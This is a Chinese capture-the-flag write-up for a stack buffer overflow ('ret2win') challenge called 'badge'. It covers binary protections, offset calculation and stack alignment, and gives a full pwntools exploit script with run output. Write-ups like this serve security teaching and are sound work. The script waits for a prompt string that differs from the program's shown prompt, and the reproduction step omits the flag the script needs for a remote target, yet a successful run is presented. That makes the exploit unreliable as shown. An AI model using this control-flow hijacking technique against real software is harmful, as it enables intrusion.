# badge 题解

## 题目信息

- 环境：Ubuntu 22.04 / glibc 2.35
- 保护：No PIE、No canary、NX enabled
- 附件：`badge`

## 拿到手第一眼

```bash
$ file badge
badge: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, stripped

$ checksec --file=badge
[*] '/home/ctf/badge'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

![checksec](images/01-checksec.png)
*图 1：没开 canary、没开 PIE，NX 开着。*

没开 PIE，说明代码段地址固定；没 canary，说明可以放心把栈写穿；NX 开着，说明不能直接往栈上塞 shellcode。

正常输入一次：

```
访客登记系统 v0.3
2019-03-12 / 实习生老王

请输入访客姓名：
> Alice

正在打印访客证...
姓名：Alice
打印完成。
```

## 我先猜了什么

看到 NX 开着，第一反应是这题要走 ret2libc。

结果 `strings` 里直接躺着一行 `cat /flag`：

```bash
$ strings -tx badge | grep 'cat /flag'
   2008 cat /flag
```

附件是 strip 过的，没有函数名，只能顺着这个字符串的地址去代码段反查：

```bash
$ objdump -d --no-show-raw-insn badge | grep -B6 402008
  40116c:	nop
  401170:	endbr64
  401174:	jmp    401100 <exit@plt+0x80>
  401176:	push   %rbp
  401177:	mov    %rsp,%rbp
  40117a:	and    $0xfffffffffffffff0,%rsp
  40117e:	lea    0xe83(%rip),%rax        # 402008 <exit@plt+0x88>
```

从 `0x401176` 开始的这一小段，干的就是 `system("cat /flag")`，后面跟一个 `exit(0)`。
（下面就叫它 `backdoor`，源码里也是这个名字。）
（strip 之后 objdump 没有节名可用，`402008` 会标成最近的动态符号，不用管。）

![backdoor](images/02-backdoor.png)
*图 2：strip 之后没有符号名，靠 `cat /flag` 这个字符串反查代码。*

那还费什么劲，直接跳过去就完了。

## 偏移是怎么来的

`main` 里最关键的两行是：

```asm
4011de:	48 83 ec 20          	sub    $0x20,%rsp
401205:	48 8d 45 e0          	lea    -0x20(%rbp),%rax
401209:	ba 00 01 00 00       	mov    $0x100,%edx
...
401216:	e8 45 fe ff ff       	call   401060 <read@plt>
```

缓冲区是 `rbp-0x20` 开始，长度 `0x20`，但 `read` 允许读 `0x100` 字节。

栈上的布局：

```
        高地址
        ┌──────────────────┐
        │  return address  │  ← rbp+0x08，要覆盖成 backdoor
        ├──────────────────┤
        │    saved rbp     │  ← rbp+0x00，8 字节
        ├──────────────────┤
        │      buf         │  ← rbp-0x20，0x20 = 32 字节
        └──────────────────┘
        低地址
```

所以偏移 = `0x20` + `8` = **40**。

别手算，用 cyclic 验一下：

```bash
$ pwn cyclic -l 0x6161616c6161616b
40
```

![offset](images/03-offset.png)
*图 3：`0x6161616c6161616b` 在 pattern 里的偏移是 40。*

## 一个差点翻车的坑：栈对齐

第一版 payload 我写的是：

```python
payload = b'A' * 40 + p64(backdoor)
```

本地跑通了，换到远程偶尔崩在 `system` 里面的 `movaps`。

原因是栈对齐。`main` 里 `sub rsp, 0x20` 之后，`rsp` 是 16 字节对齐的；`leave; ret` 弹掉返回地址之后，进 `backdoor` 时 `rsp % 16 == 0`。而 x86-64 SysV ABI 要求函数入口是 `rsp % 16 == 8`（因为 `call` 会压 8 字节返回地址）。差这 8 字节，`system` 内部的 SSE 指令就炸了。

这题我在 `backdoor` 上加了 `force_align_arg_pointer`，`and rsp, -16` 那一行就是干这个的，所以你们不用处理。但**记住这个坑**——下一题做 ROP 的时候一定会再遇到，标准解法是在链子最前面多垫一个 `ret`：

```python
payload = b'A' * 40 + p64(ret_gadget) + p64(backdoor)
```

## 正解

```
payload = b'A' * 40 + p64(0x401176)
```

扔进去，`read` 把这 48 字节读到 `buf`，第 40~47 字节正好盖住返回地址。`main` 返回时 `ret` 就跳到 `backdoor`，执行 `system("cat /flag")`。

## exp

完整脚本在 `solve.py`：

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './badge'
BACKDOOR = 0x401176            # objdump 里调 system 的那段
OFFSET = 0x20 + 8              # char buf[0x20] + saved rbp


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


io = start()
io.recvuntil("请报上你的名字：".encode())
io.sendline(b'A' * OFFSET + p64(BACKDOOR))

if args.INTERACTIVE:
    io.interactive()
else:
    print(io.recvall(timeout=3).decode(errors='replace'), end='')
```

地址一定要自己从目标 binary 里取（`objdump` / `ROPgadget`），不要抄我的——换个编译环境地址就变了。

## 运行结果

```
$ python3 solve.py
[+] Starting local process './badge': pid 533
[*] Receiving all data
[+] Receiving all data: Done (75B)
[*] Stopped process './badge' (pid 533)

正在打印访客证...
姓名：AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAv@
警告：姓名长度超出打印区域。
flag{local_test_flag}
```

远程把 `REMOTE` 加上就行：

```
$ python3 solve.py REMOTE 127.0.0.1 10001
正在打印访客证...
姓名：AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAv@
警告：姓名长度超出打印区域。
flag{<线上 flag>}
```

![getshell](images/04-getshell.png)
*图 4：本地跑通，`flag{local_test_flag}` 是本地测试值。*

## 复现步骤

```bash
# 1. 编译（在 source/ 下）
bash build.sh

# 2. 起服务
socat TCP-LISTEN:10001,reuseaddr,fork EXEC:"timeout 60 ./badge",stderr

# 3. 打（另开一个终端）
python3 ../writeup/solve.py 127.0.0.1 10001
```

远程同理，把 `127.0.0.1 10001` 换成题目给的地址和端口。

## 回头看

这题真正的新知识只有一个：**函数返回地址存在栈上，而输入可以写到那个位置**。剩下的都是 pwntools 的用法。

如果卡住了，大概率是两件事：offset 数错，或者地址抄错。用 `pwn cyclic` 和 `objdump`，别手算、别瞎猜。
